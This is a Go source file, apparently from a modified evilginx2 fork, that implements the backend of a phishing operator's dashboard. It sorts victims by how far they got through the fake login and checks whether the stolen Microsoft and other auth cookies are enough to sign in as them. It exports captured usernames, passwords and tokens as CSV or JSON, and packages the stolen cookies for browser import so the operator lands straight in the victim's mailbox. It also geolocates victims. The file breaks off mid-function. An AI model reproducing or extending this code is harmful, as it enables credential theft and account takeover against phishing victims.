package core

import (
	"crypto/rc4"
	"crypto/x509"
	"encoding/base64"
	"encoding/csv"
	"encoding/json"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	"gopkg.in/yaml.v2"

	tgbotapi "github.com/go-telegram-bot-api/telegram-bot-api/v5"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

// ===========================================================================
// DTOs
// ===========================================================================

type panelGeo struct {
	Country    string `json:"country"`
	CountryISO string `json:"country_iso"`
	City       string `json:"city"`
	ISP        string `json:"isp"`
	VPN        bool   `json:"vpn"`
	Proxy      bool   `json:"proxy"`
	Datacenter bool   `json:"datacenter"`
}

type panelSession struct {
	Id         int    `json:"id"`
	Phishlet   string `json:"phishlet"`
	Username   string `json:"username"`
	Password   string `json:"password"`
	RemoteAddr string `json:"remote_addr"`
	UserAgent  string `json:"useragent"`
	LandingURL string `json:"landing_url"`
	CreateTime int64  `json:"create_time"`
	UpdateTime int64  `json:"update_time"`
	HasTokens  bool   `json:"has_tokens"`
	TokenCount int    `json:"token_count"`
	// Stage/Usable are the truthful view: Usable is only true once the provider
	// confirmed the login, so an abandoned email entry never looks captured.
	Stage     int    `json:"stage"`
	StageName string `json:"stage_name"`
	// Usable requires cookie evidence, not just a submitted password. UsableReason
	// always says why, and MissingCookies lists what a partial capture lacks.
	Usable         bool                                        `json:"usable"`
	UsableReason   string                                      `json:"usable_reason"`
	MissingCookies []string                                    `json:"missing_cookies,omitempty"`
	Custom         map[string]string                           `json:"custom,omitempty"`
	BodyTokens     map[string]string                           `json:"body_tokens,omitempty"`
	HttpTokens     map[string]string                           `json:"http_tokens,omitempty"`
	CookieTokens   map[string]map[string]*database.CookieToken `json:"tokens,omitempty"`
	Geo            *panelGeo                                   `json:"geo,omitempty"`
	Reviewed       bool                                        `json:"reviewed"`
}

// usableState applies the cookie-evidence rule at read time, so rows written
// before the rule existed (or promoted on weaker evidence) are corrected here too.
//
// Usable is decided by evidence, not by the stage machine: a complete set of the
// phishlet's declared auth cookies is the thing that actually signs a victim in.
// The stage is only a fallback for phishlets that declare no tokens, and it keeps
// a session that has captured nothing at all from reading as usable.
func (ds *DashboardServer) usableState(s *database.Session) (bool, string, []string) {
	st := effectiveStage(s)
	pl, err := ds.cfg.GetPhishlet(s.Phishlet)
	if err != nil || pl == nil {
		if st >= database.StageAuthenticated {
			return true, "authenticated (phishlet not loaded, cookie evidence unchecked)", nil
		}
		return false, "stage: " + stageName(st), nil
	}
	rs := &Session{CookieTokens: s.CookieTokens}
	// BitM phishlets already declare the provider's real session cookies in
	// bitm_auth_cookies (and freeze only after one of them arrives). That list
	// also handles alternative flows — Microsoft consumer uses __Host-MSAAUTH/
	// WLSSC instead of the AAD ESTSAUTH family — which the AND-shaped auth_tokens
	// section cannot express.
	if pl.Bitm && st >= database.StageAuthenticated {
		if name := rs.BitmAuthCookie(pl.bitmAuthCookies); name != "" {
			return true, "bitm auth cookie captured: " + name, nil
		}
	}
	declared := 0
	for _, v := range pl.cookieAuthTokens {
		for _, at := range v {
			if !at.optional {
				declared++
			}
		}
	}
	if declared == 0 {
		// Nothing to check against: fall back to password + provider confirmation.
		if st >= database.StageAuthenticated {
			return true, "phishlet declares no auth cookies; password + provider confirmation", nil
		}
		return false, "stage: " + stageName(st), nil
	}
	missing := rs.MissingCookieAuthTokens(pl.cookieAuthTokens)
	if len(missing) == 0 {
		if rs.HasAnyCookieAuthToken(pl.cookieAuthTokens) {
			return true, "all declared auth cookies captured", nil
		}
		return false, "no declared auth cookies captured yet", nil
	}
	flat := []string{}
	for d, names := range missing {
		for _, n := range names {
			flat = append(flat, d+":"+n)
		}
	}
	sort.Strings(flat)
	var req []string
	for d, set := range pl.cookieAuthTokens {
		for _, at := range set {
			if !at.optional {
				req = append(req, d+"/"+at.label())
			}
		}
	}
	sort.Strings(req)
	log.Debug("usable check: session=%d phishlet=%s missing=[%s] buckets=%d required=[%s]",
		s.Id, s.Phishlet, strings.Join(flat, ","), len(pl.cookieAuthTokens), strings.Join(req, ","))
	return false, "missing auth cookies: " + missingSummary(missing), flat
}

func (ds *DashboardServer) toPanelSession(s *database.Session) *panelSession {
	count := 0
	for _, g := range s.CookieTokens {
		count += len(g)
	}
	count += len(s.BodyTokens) + len(s.HttpTokens)

	ps := &panelSession{
		Id:           s.Id,
		Phishlet:     s.Phishlet,
		Username:     s.Username,
		Password:     s.Password,
		RemoteAddr:   s.RemoteAddr,
		UserAgent:    s.UserAgent,
		LandingURL:   s.LandingURL,
		CreateTime:   s.CreateTime,
		UpdateTime:   s.UpdateTime,
		HasTokens:    hasTokens(s),
		TokenCount:   count,
		Stage:        effectiveStage(s),
		BodyTokens:   s.BodyTokens,
		HttpTokens:   s.HttpTokens,
		CookieTokens: s.CookieTokens,
		Custom:       s.Custom,
		Reviewed:     s.Reviewed,
	}
	ps.StageName = stageName(ps.Stage)
	ps.Usable, ps.UsableReason, ps.MissingCookies = ds.usableState(s)
	if g := geoFromCustom(s.Custom); g != nil {
		ps.Geo = g
	}
	return ps
}

// effectiveStage is the truthful view of how far a victim got. Rows captured
// before the stage field existed fall back to what can be derived from them.
func effectiveStage(s *database.Session) int {
	if s.Stage > database.StageVisited {
		return s.Stage
	}
	tk := hasTokens(s)
	switch {
	case tk && s.Password != "":
		return database.StageAuthenticated
	case tk || s.Password != "":
		return database.StageCredentials
	case s.Username != "":
		return database.StageEmail
	}
	return database.StageVisited
}

func stageName(stage int) string {
	switch stage {
	case database.StageAuthenticated:
		return "authenticated"
	case database.StageCredentials:
		return "credentials only"
	case database.StageEmail:
		return "email only"
	}
	return "visited"
}

func geoFromCustom(c map[string]string) *panelGeo {
	if c == nil {
		return nil
	}
	if c["geo_country_name"] == "" && c["geo_city_name"] == "" && c["geo_isp"] == "" {
		return nil
	}
	return &panelGeo{
		Country:    c["geo_country_name"],
		CountryISO: c["geo_country_code"],
		City:       c["geo_city_name"],
		ISP:        c["geo_isp"],
		VPN:        c["geo_vpn"] == "true",
		Proxy:      c["geo_proxy"] == "true",
		Datacenter: c["geo_datacenter"] == "true",
	}
}

// ===========================================================================
// overview / system
// ===========================================================================

func (ds *DashboardServer) handleOverview(w http.ResponseWriter, r *http.Request) {
	if err := ds.reloadSessions(); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	sessions := ds.cachedSessions()
	sessions = ds.filterSessionsForRequest(r, sessions)

	withTokens := 0
	authenticated := 0
	credentialsOnly := 0
	emailOnly := 0
	uniqueIPs := map[string]bool{}
	byPhishlet := map[string]int{}
	byCountry := map[string]int{}
	var lastCapture int64
	for _, s := range sessions {
		if hasTokens(s) {
			withTokens++
		}
		if s.RemoteAddr != "" {
			uniqueIPs[s.RemoteAddr] = true
		}
		byPhishlet[s.Phishlet]++
		if s.CreateTime > lastCapture {
			lastCapture = s.CreateTime
		}
		if cn := s.Custom["geo_country_name"]; cn != "" {
			byCountry[cn]++
		}
		// Count by evidence, not by the stage machine, so the headline agrees with
		// the per-row badges: a promoted row with incomplete cookies (e.g. no
		// ESTSAUTH) is partial, and a row with complete cookies is authenticated
		// even if it never passed through an auth_url hop.
		if usable, _, _ := ds.usableState(s); usable {
			authenticated++
		} else {
			switch effectiveStage(s) {
			case database.StageAuthenticated, database.StageCredentials:
				credentialsOnly++
			case database.StageEmail:
				emailOnly++
			}
		}
	}

	// 14-day timeline
	now := time.Now().UTC()
	dayStart := now.Truncate(24 * time.Hour)
	type dayCount struct {
		Day   string `json:"day"`
		Count int    `json:"count"`
	}
	timeline := make([]dayCount, 14)
	bucket := map[int64]int{}
	for _, s := range sessions {
		d := time.Unix(s.CreateTime, 0).UTC().Truncate(24 * time.Hour)
		bucket[d.Unix()]++
	}
	for i := 13; i >= 0; i-- {
		d := dayStart.AddDate(0, 0, -i)
		timeline[13-i] = dayCount{Day: d.Format("01-02"), Count: bucket[d.Unix()]}
	}

	type plCount struct {
		Phishlet string `json:"phishlet"`
		Count    int    `json:"count"`
	}
	topPhishlets := make([]plCount, 0, len(byPhishlet))
	for k, v := range byPhishlet {
		topPhishlets = append(topPhishlets, plCount{k, v})
	}
	sort.Slice(topPhishlets, func(i, j int) bool { return topPhishlets[i].Count > topPhishlets[j].Count })

	type cnCount struct {
		Country string `json:"country"`
		Count   int    `json:"count"`
	}
	topCountries := make([]cnCount, 0, len(byCountry))
	for k, v := range byCountry {
		topCountries = append(topCountries, cnCount{k, v})
	}
	sort.Slice(topCountries, func(i, j int) bool { return topCountries[i].Count > topCountries[j].Count })
	if len(topCountries) > 8 {
		topCountries = topCountries[:8]
	}

	enabledCount := len(ds.cfg.GetEnabledSites())
	lureCount := ds.cfg.GetLureCount()
	if _, allowed, restricted := ds.phishletScopeFromRequest(r); restricted {
		enabledCount, lureCount = 0, 0
		for _, name := range ds.cfg.GetEnabledSites() {
			if allowed[name] {
				enabledCount++
			}
		}
		for _, l := range ds.cfg.lures {
			if l != nil && allowed[l.Phishlet] {
				lureCount++
			}
		}
	}
	writeJSON(w, 200, map[string]interface{}{
		"total_sessions":    len(sessions),
		"with_tokens":       withTokens,
		"no_tokens":         len(sessions) - withTokens,
		"authenticated":     authenticated,
		"credentials_only":  credentialsOnly,
		"email_only":        emailOnly,
		"partial":           credentialsOnly + emailOnly,
		"unique_ips":        len(uniqueIPs),
		"active_sessions":   ds.activeSessionCount(),
		"last_capture":      lastCapture,
		"timeline":          timeline,
		"top_phishlets":     topPhishlets,
		"top_countries":     topCountries,
		"enabled_phishlets": enabledCount,
		"lures":             lureCount,
		"sleeping":          ds.cfg.IsSleeping(),
	})
}

func (ds *DashboardServer) handleSystem(w http.ResponseWriter, r *http.Request) {
	out := map[string]interface{}{
		"version":          VERSION,
		"commit":           COMMIT,
		"uptime":           int64(time.Since(ds.started).Seconds()),
		"now":              time.Now().Unix(),
		"domain":           ds.cfg.GetBaseDomain(),
		"external_ip":      ds.cfg.GetServerExternalIP(),
		"https_port":       ds.cfg.GetHttpsPort(),
		"dns_port":         ds.cfg.GetDnsPort(),
		"autocert":         ds.cfg.IsAutocertEnabled(),
		"strip_headers":    ds.cfg.IsStripHeadersEnabled(),
		"force_login":      ds.cfg.IsForceLoginEnabled(),
		"login_prompt":     ds.cfg.GetLoginPrompt(),
		"unauth_redirect":  ds.cfg.IsUnauthRedirectEnabled(),
		"block_vpn":        ds.cfg.GetBlockVPN(),
		"geoip":            ds.cfg.GetGeoIP() != nil,
		"telegram":         ds.cfg.GetTelegramBotToken() != "" && ds.cfg.GetTelegramChatID() != "",
		"gophish":          ds.cfg.GetGoPhishAdminUrl() != "" && ds.cfg.GetGoPhishApiKey() != "",
		"turnstile":        ds.cfg.GetTurnstileSiteKey() != "",
		"blacklist_mode":   ds.cfg.GetBlacklistMode(),
		"active_hostnames": ds.cfg.GetActiveHostnames(""),
		"auth":             ds.credsEnabled(),
	}
	if ds.bl != nil {
		blIps, blMasks := ds.bl.GetStats()
		out["blacklist_ips"] = blIps
		out["blacklist_masks"] = blMasks
	}
	if ds.crtDb != nil && ds.crtDb.wildcardCert != nil && len(ds.crtDb.wildcardCert.Certificate) > 0 {
		out["wildcard_domain"] = ds.crtDb.wildcardDomain
	}
	out["cert"] = ds.certStatus()
	writeJSON(w, 200, out)
}

// certStatus returns info about the loaded wildcard certificate, if any.
func (ds *DashboardServer) certStatus() map[string]interface{} {
	res := map[string]interface{}{"loaded": false}
	if ds.crtDb == nil || ds.crtDb.wildcardCert == nil || len(ds.crtDb.wildcardCert.Certificate) == 0 {
		return res
	}
	cert, err := parseCertDER(ds.crtDb.wildcardCert.Certificate[0])
	if err != nil {
		return res
	}
	res["loaded"] = true
	res["subject"] = cert.Subject.CommonName
	res["issuer"] = cert.Issuer.CommonName
	res["not_before"] = cert.NotBefore.Unix()
	res["not_after"] = cert.NotAfter.Unix()
	res["days_left"] = int(time.Until(cert.NotAfter).Hours() / 24)

	// locate the wildcard cert file for display
	cfgDir := ds.cfgDir()
	for _, p := range []string{
		filepath.Join(cfgDir, "crt", "wildcard", "fullchain.pem"),
		filepath.Join(cfgDir, "wildcard.pem"),
	} {
		if _, err := os.Stat(p); err == nil {
			res["path"] = p
			break
		}
	}
	return res
}

func (ds *DashboardServer) cfgDir() string {
	if ds.cfg != nil && ds.cfg.cfg != nil {
		if p := ds.cfg.cfg.ConfigFileUsed(); p != "" {
			return filepath.Dir(p)
		}
	}
	return "."
}

// ===========================================================================
// sessions
// ===========================================================================

func (ds *DashboardServer) handleSessions(w http.ResponseWriter, r *http.Request) {
	if err := ds.reloadSessions(); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	sessions := ds.cachedSessions()
	sessions = ds.filterSessionsForRequest(r, sessions)

	q := r.URL.Query()
	search := strings.ToLower(strings.TrimSpace(q.Get("search")))
	phishlet := q.Get("phishlet")
	tokenFilter := q.Get("tokens")
	stageFilter := strings.ToLower(strings.TrimSpace(q.Get("stage")))
	sortField := q.Get("sort")
	sortDir := q.Get("dir")

	plSet := map[string]bool{}
	filtered := make([]*database.Session, 0, len(sessions))
	for _, s := range sessions {
		plSet[s.Phishlet] = true
		if phishlet != "" && s.Phishlet != phishlet {
			continue
		}
		if tokenFilter == "yes" && !hasTokens(s) {
			continue
		}
		if tokenFilter == "no" && hasTokens(s) {
			continue
		}
		if stageFilter != "" && stageFilter != "all" {
			st := effectiveStage(s)
			switch stageFilter {
			case "usable", "authenticated":
				if st < database.StageAuthenticated {
					continue
				}
			case "partial":
				if st < database.StageEmail || st >= database.StageAuthenticated {
					continue
				}
			case "email":
				if st != database.StageEmail {
					continue
				}
			case "credentials":
				if st != database.StageCredentials {
					continue
				}
			case "visited":
				if st != database.StageVisited {
					continue
				}
			}
		}
		if search != "" {
			if !strings.Contains(strings.ToLower(s.Username), search) &&
				!strings.Contains(strings.ToLower(s.Password), search) &&
				!strings.Contains(strings.ToLower(s.Phishlet), search) &&
				!strings.Contains(strings.ToLower(s.RemoteAddr), search) &&
				!strings.Contains(strings.ToLower(s.UserAgent), search) {
				continue
			}
		}
		filtered = append(filtered, s)
	}

	lessFn := func(i, j int) bool {
		a, b := filtered[i], filtered[j]
		switch sortField {
		case "username":
			return strings.ToLower(a.Username) < strings.ToLower(b.Username)
		case "phishlet":
			return a.Phishlet < b.Phishlet
		case "remote_addr":
			return a.RemoteAddr < b.RemoteAddr
		case "tokens":
			return a.Id < b.Id
		default:
			return a.CreateTime < b.CreateTime
		}
	}
	asc := sortDir == "asc"
	if sortField == "" {
		sortField = "create_time"
	}
	sort.SliceStable(filtered, func(i, j int) bool {
		if asc {
			return lessFn(i, j)
		}
		return lessFn(j, i)
	})

	total := len(filtered)
	limit := parseIntDefault(q.Get("limit"), 50)
	offset := parseIntDefault(q.Get("offset"), 0)
	if limit <= 0 {
		limit = 50
	}
	end := offset + limit
	if offset > total {
		offset = total
	}
	if end > total {
		end = total
	}
	page := filtered[offset:end]

	out := make([]*panelSession, 0, len(page))
	for _, s := range page {
		out = append(out, ds.toPanelSession(s))
	}

	plNames := make([]string, 0, len(plSet))
	for k := range plSet {
		plNames = append(plNames, k)
	}
	sort.Strings(plNames)

	writeJSON(w, 200, map[string]interface{}{
		"sessions":  out,
		"total":     total,
		"offset":    offset,
		"limit":     limit,
		"phishlets": plNames,
	})
}

func (ds *DashboardServer) handleSessionDetail(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid session id")
		return
	}
	s, err := ds.db.GetSessionById(id)
	if err != nil {
		jsonErr(w, 404, "session not found")
		return
	}
	if !ds.inScope(r, s) {
		jsonErr(w, 404, "session not found")
		return
	}
	writeJSON(w, 200, ds.toPanelSession(s))
}

func (ds *DashboardServer) handleSessionDelete(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid session id")
		return
	}
	s, err := ds.db.GetSessionById(id)
	if err != nil {
		jsonErr(w, 404, "session not found")
		return
	}
	if !ds.inScope(r, s) {
		jsonErr(w, 404, "session not found")
		return
	}
	ds.saveBitmLinkFromSession(s)
	if err := ds.db.DeleteSessionById(id); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	ds.forgetLiveSession(s.SessionId)
	_ = ds.reloadSessions()
	writeJSON(w, 200, map[string]string{"status": "deleted"})
}

func (ds *DashboardServer) handleSessionsBulkDelete(w http.ResponseWriter, r *http.Request) {
	var payload struct {
		Ids []int `json:"ids"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	deleted := 0
	for _, id := range payload.Ids {
		s, err := ds.db.GetSessionById(id)
		if err != nil || !ds.inScope(r, s) {
			continue
		}
		ds.saveBitmLinkFromSession(s)
		if err := ds.db.DeleteSessionById(id); err == nil {
			ds.forgetLiveSession(s.SessionId)
			deleted++
		}
	}
	ds.db.Flush()
	_ = ds.reloadSessions()
	writeJSON(w, 200, map[string]interface{}{"deleted": deleted})
}

func (ds *DashboardServer) handleSessionsClear(w http.ResponseWriter, r *http.Request) {
	sessions, err := ds.db.ListSessions()
	if err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	deleted := 0
	for _, s := range sessions {
		if !ds.inScope(r, s) {
			continue
		}
		ds.saveBitmLinkFromSession(s)
		if err := ds.db.DeleteSessionById(s.Id); err == nil {
			ds.forgetLiveSession(s.SessionId)
			deleted++
		}
	}
	ds.db.Flush()
	_ = ds.reloadSessions()
	writeJSON(w, 200, map[string]interface{}{"deleted": deleted})
}

func (ds *DashboardServer) handleSessionsExport(w http.ResponseWriter, r *http.Request) {
	if err := ds.reloadSessions(); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	sessions := ds.cachedSessions()
	sessions = ds.filterSessionsForRequest(r, sessions)
	sort.Slice(sessions, func(i, j int) bool { return sessions[i].CreateTime > sessions[j].CreateTime })

	format := r.URL.Query().Get("format")
	if format == "" {
		format = "csv"
	}
	switch format {
	case "json":
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=sessions_%d.json", time.Now().Unix()))
		json.NewEncoder(w).Encode(sessions)
	default:
		w.Header().Set("Content-Type", "text/csv")
		w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=sessions_%d.csv", time.Now().Unix()))
		cw := csv.NewWriter(w)
		defer cw.Flush()
		cw.Write([]string{"ID", "Phishlet", "Username", "Password", "Remote Address", "User-Agent", "Landing URL", "Tokens", "Created (UTC)"})
		for _, s := range sessions {
			cw.Write([]string{
				strconv.Itoa(s.Id), s.Phishlet, s.Username, s.Password, s.RemoteAddr, s.UserAgent, s.LandingURL,
				strconv.FormatBool(hasTokens(s)),
				time.Unix(s.CreateTime, 0).UTC().Format("2006-01-02 15:04:05"),
			})
		}
	}
}

// handleSessionCookies returns Cookie-Editor compatible JSON + a ready Cookie header.
// Shape is identical to the legacy /api/cookies/{id} endpoint so the browser
// extension contract is preserved.
// exportCookieAttrs normalises a captured cookie for a browser import. __Host-
// cookies must be host-only, secure and on "/"; exporting them as insecure
// domain cookies makes Chrome reject them, which shows up as Google's "problem
// with your cookie settings".
func exportCookieAttrs(domain string, tok *database.CookieToken) (string, bool, bool, string) {
	path := tok.Path
	if path == "" {
		path = "/"
	}
	cd, hostOnly, secure := domain, !strings.HasPrefix(domain, "."), tok.Secure
	if strings.HasPrefix(tok.Name, "__Host-") {
		return strings.TrimPrefix(domain, "."), true, true, "/"
	}
	if strings.HasPrefix(tok.Name, "__Secure-") {
		secure = true
	}
	return cd, hostOnly, secure, path
}

// cookieExportTargetURL is where a cookie-export takeover should land. Opening
// Microsoft's login host after injecting the jar just shows a sign-in page;
// consumer Outlook cookies open the live mailbox directly, while work accounts
// belong on Outlook on the web.
func cookieExportTargetURL(phishlet string, pl *Phishlet, domains map[string]map[string]*database.CookieToken) string {
	if strings.EqualFold(phishlet, "Msoft") {
		for d := range domains {
			dl := strings.ToLower(strings.TrimPrefix(d, "."))
			if dl == "live.com" || strings.HasSuffix(dl, ".live.com") {
				return "https://outlook.live.com/mail/0/"
			}
		}
		return "https://outlook.office.com/mail/"
	}
	if pl != nil {
		if u := pl.GetLoginUrl(); u != "" {
			return u
		}
	}
	// Prefer a stable order; map iteration used to pick a random cookie host.
	keys := make([]string, 0, len(domains))
	for domain := range domains {
		keys = append(keys, domain)
	}
	sort.Strings(keys)
	if len(keys) > 0 {
		return "https://" + strings.TrimPrefix(keys[0], ".")
	}
	return ""
}

// cookieExport is Cookie-Editor compatible JSON, also used for the durable
// cookie snapshot kept with each live link so local transfer still works after
// session history is cleared.
type cookieExport struct {
	Name           string  `json:"name"`
	Value          string  `json:"value"`
	Domain         string  `json:"domain"`
	HostOnly       bool    `json:"hostOnly"`
	Path           string  `json:"path"`
	Secure         bool    `json:"secure"`
	HttpOnly       bool    `json:"httpOnly"`
	SameSite       string  `json:"sameSite"`
	Session        bool    `json:"session"`
	ExpirationDate int64   `json:"expirationDate"`
	StoreID        *string `json:"storeId,omitempty"`
}

func cookieExportsFromTokens(tokens map[string]map[string]*database.CookieToken) []cookieExport {
	expiry := time.Now().AddDate(1, 0, 0).Unix()
	cookies := []cookieExport{}
	for domain, group := range tokens {
		for _, tok := range group {
			if tok == nil || tok.Value == "" {
				continue
			}
			cd, hostOnly, secure, path := exportCookieAttrs(domain, tok)
			cookies = append(cookies, cookieExport{
				Name: tok.Name, Value: tok.Value, Domain: cd, HostOnly: hostOnly, Path: path,
				Secure: secure, HttpOnly: tok.HttpOnly, SameSite: "Lax", Session: false,
				ExpirationDate: expiry,
			})
		}
	}
	sort.Slice(cookies, func(i, j int) bool {
		if cookies[i].Domain == cookies[j].Domain {
			return cookies[i].Name < cookies[j].Name
		}
		return cookies[i].Domain < cookies[j].Domain
	})
	return cookies
}

func cookieHeaderFromExports(cookies []cookieExport) string {
	parts := make([]string, 0, len(cookies))
	for _, c := range cookies {
		parts = append(parts, c.Name+"="+c.Value)
	}
	return strings.Join(parts, "; ")
}

func validExportURL(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return ""
	}
	u, err := url.Parse(raw)
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return ""
	}
	return raw
}

func looksLikeLoginURL(raw string) bool {
	l := strings.ToLower(strings.TrimSpace(raw))
	if l == "" {
		return false
	}
	for _, needle := range []string{"/signin", "/sign-in", "/login", "/challenge", "/auth/", "login.", "signin."} {
		if strings.Contains(l, needle) {
			return true
		}
	}
	return false
}

// exportTargetURL chooses the page a local takeover should open. Dynamic
// provider captures carry the verified inbox URL / provider URL in Custom, so
// they must not fall back to an arbitrary cookie domain (which used to open
// proton.me or an API host instead of the mailbox).
func exportTargetURL(phishlet string, pl *Phishlet, custom map[string]string, domains map[string]map[string]*database.CookieToken, lastURL string) string {
	if strings.EqualFold(phishlet, "dynamic") {
		if strings.EqualFold(strings.TrimSpace(custom["verification_status"]), "verified") {
			if u := validExportURL(custom["verification_url"]); u != "" {
				return u
			}
		}
		if u := validExportURL(custom["provider_url"]); u != "" {
			return u
		}
	}
	if u := validExportURL(lastURL); u != "" && !looksLikeLoginURL(u) {
		return u
	}
	if u := validExportURL(custom["cookies_target_url"]); u != "" {
		return u
	}
	return cookieExportTargetURL(phishlet, pl, domains)
}

func (ds *DashboardServer) lastURLForSession(s *database.Session) string {
	if s == nil || ds == nil || ds.hp == nil || ds.hp.bitm == nil {
		return ""
	}
	tok := strings.TrimSpace(s.Custom["bitm_token"])
	if tok == "" {
		return ""
	}
	return ds.hp.bitm.profileURLForToken(tok)
}

func (ds *DashboardServer) sessionTargetURL(s *database.Session) string {
	if s == nil {
		return ""
	}
	var pl *Phishlet
	if ds != nil && ds.cfg != nil {
		pl, _ = ds.cfg.GetPhishlet(s.Phishlet)
	}
	return exportTargetURL(s.Phishlet, pl, s.Custom, s.CookieTokens, ds.lastURLForSession(s))
}

func linkSnapshotCookieCount(link *database.BitmLink) int {
	if link == nil {
		return 0
	}
	raw := strings.TrimSpace(link.Custom["cookies_json"])
	if raw == "" {
		return 0
	}
	var cookies []cookieExport
	if json.Unmarshal([]byte(raw), &cookies) != nil {
		return 0
	}
	return len(cookies)
}

func snapshotCookieLink(link *database.BitmLink, tokens map[string]map[string]*database.CookieToken, targetURL string) {
	if link == nil {
		return
	}
	cookies := cookieExportsFromTokens(tokens)
	if len(cookies) == 0 {
		return
	}
	raw, err := json.Marshal(cookies)
	if err != nil {
		return
	}
	if link.Custom == nil {
		link.Custom = map[string]string{}
	}
	link.Custom["cookies_json"] = string(raw)
	if u := validExportURL(targetURL); u != "" {
		link.Custom["cookies_target_url"] = u
	}
	link.CookieCount = len(cookies)
}

func (ds *DashboardServer) cookiePayloadForSession(s *database.Session, link *database.BitmLink) map[string]interface{} {
	if s == nil {
		return nil
	}
	if link == nil && ds != nil && ds.db != nil {
		if tok := strings.TrimSpace(s.Custom["bitm_token"]); tok != "" {
			if l, err := ds.db.GetBitmLink(tok); err == nil {
				link = l
			}
		}
	}
	cookies := cookieExportsFromTokens(s.CookieTokens)
	targetURL := ds.sessionTargetURL(s)
	custom := s.Custom
	var lc map[string]string
	var linkToken, linkLabel string
	sessionID := interface{}(s.Id)
	if link != nil {
		lc = link.Custom
		linkToken = link.Token
		linkLabel = link.Label
		if link.SessionDbId > 0 {
			sessionID = link.SessionDbId
		} else if link.SessionId != "" {
			sessionID = link.SessionId
		}
		if u := validExportURL(link.Custom["cookies_target_url"]); u != "" {
			targetURL = u
		} else if !strings.EqualFold(link.Phishlet, s.Phishlet) {
			var pl *Phishlet
			if ds != nil && ds.cfg != nil {
				pl, _ = ds.cfg.GetPhishlet(link.Phishlet)
			}
			if u := exportTargetURL(link.Phishlet, pl, link.Custom, s.CookieTokens, ""); u != "" {
				targetURL = u
			}
		}
	}
	username := firstNonEmpty(s.Username, linkUsername(link))
	password := firstNonEmpty(s.Password, linkPassword(link))
	return map[string]interface{}{
		"session_id":       sessionID,
		"link_token":       linkToken,
		"link_label":       linkLabel,
		"phishlet":         s.Phishlet,
		"kind":             linkKind(link, s.Phishlet),
		"username":         username,
		"password":         password,
		"remote_addr":      s.RemoteAddr,
		"landing_url":      s.LandingURL,
		"create_time":      s.CreateTime,
		"cookies":          cookies,
		"target_url":       targetURL,
		"takeover_url":     s.Custom["bitm_takeover_url"],
		"provider_label":   firstNonEmpty(custom["provider_label"], linkCustom(lc, "provider_label")),
		"provider_host":    firstNonEmpty(custom["provider_host"], linkCustom(lc, "provider_host")),
		"provider_url":     firstNonEmpty(custom["provider_url"], linkCustom(lc, "provider_url")),
		"campaign":         firstNonEmpty(custom["campaign"], linkCustom(lc, "campaign")),
		"status":           firstNonEmpty(custom["verification_status"], linkCustom(lc, "verification_status")),
		"provider_storage": firstNonEmpty(custom["provider_storage"], linkCustom(lc, "provider_storage")),
		"count":            len(cookies),
		"cookie_header":    cookieHeaderFromExports(cookies),
	}
}

func linkUsername(link *database.BitmLink) string {
	if link == nil {
		return ""
	}
	return link.Username
}
func linkPassword(link *database.BitmLink) string {
	if link == nil {
		return ""
	}
	return link.Password
}
func linkCustom(custom map[string]string, key string) string {
	if custom == nil {
		return ""
	}
	return custom[key]
}
func linkKind(link *database.BitmLink, fallback string) string {
	if link != nil && link.Kind != "" {
		return link.Kind
	}
	if link != nil && link.Phishlet != "" {
		return link.Phishlet
	}
	return fallback
}

func (ds *DashboardServer) cookiePayloadForLink(link *database.BitmLink) map[string]interface{} {
	if link == nil {
		return nil
	}
	var cookies []cookieExport
	if raw := strings.TrimSpace(link.Custom["cookies_json"]); raw != "" {
		_ = json.Unmarshal([]byte(raw), &cookies)
	}
	if len(cookies) == 0 {
		return nil
	}
	targetURL := validExportURL(link.Custom["cookies_target_url"])
	if targetURL == "" {
		var pl *Phishlet
		if ds != nil && ds.cfg != nil {
			pl, _ = ds.cfg.GetPhishlet(link.Phishlet)
		}
		lastURL := ""
		if ds != nil && ds.hp != nil && ds.hp.bitm != nil {
			lastURL = ds.hp.bitm.profileURLForToken(link.Token)
		}
		targetURL = exportTargetURL(link.Phishlet, pl, link.Custom, nil, lastURL)
	}
	sessionID := interface{}(link.SessionId)
	if link.SessionDbId > 0 {
		sessionID = link.SessionDbId
	}
	status := link.Custom["verification_status"]
	if status == "" && link.CookieCount > 0 {
		status = "verified"
	}
	return map[string]interface{}{
		"session_id":       sessionID,
		"link_token":       link.Token,
		"link_label":       link.Label,
		"phishlet":         link.Phishlet,
		"kind":             linkKind(link, link.Phishlet),
		"username":         link.Username,
		"password":         link.Password,
		"landing_url":      link.LandingURL,
		"cookies":          cookies,
		"target_url":       targetURL,
		"takeover_url":     link.TakeoverURL,
		"provider_label":   link.Custom["provider_label"],
		"provider_host":    link.Custom["provider_host"],
		"provider_url":     link.Custom["provider_url"],
		"campaign":         link.Custom["campaign"],
		"status":           status,
		"provider_storage": link.Custom["provider_storage"],
		"count":            len(cookies),
		"cookie_header":    cookieHeaderFromExports(cookies),
	}
}

func (ds *DashboardServer) attachProviderStorage(payload map[string]interface{}, token string, isDynamic bool) {
	if payload == nil || !isDynamic || ds == nil || ds.hp == nil || ds.hp.bitm == nil || strings.TrimSpace(token) == "" {
		return
	}
	if s, _ := payload["provider_storage"].(string); strings.TrimSpace(s) != "" {
		return
	}
	if !ds.hp.bitm.profileExists(token) {
		return
	}
	if raw := ds.hp.bitm.ensureDynamicStorage(token, 12*time.Second); raw != "" {
		payload["provider_storage"] = raw
	}
}

func (ds *DashboardServer) handleSessionCookies(w http.ResponseWriter, r *http.Request) {
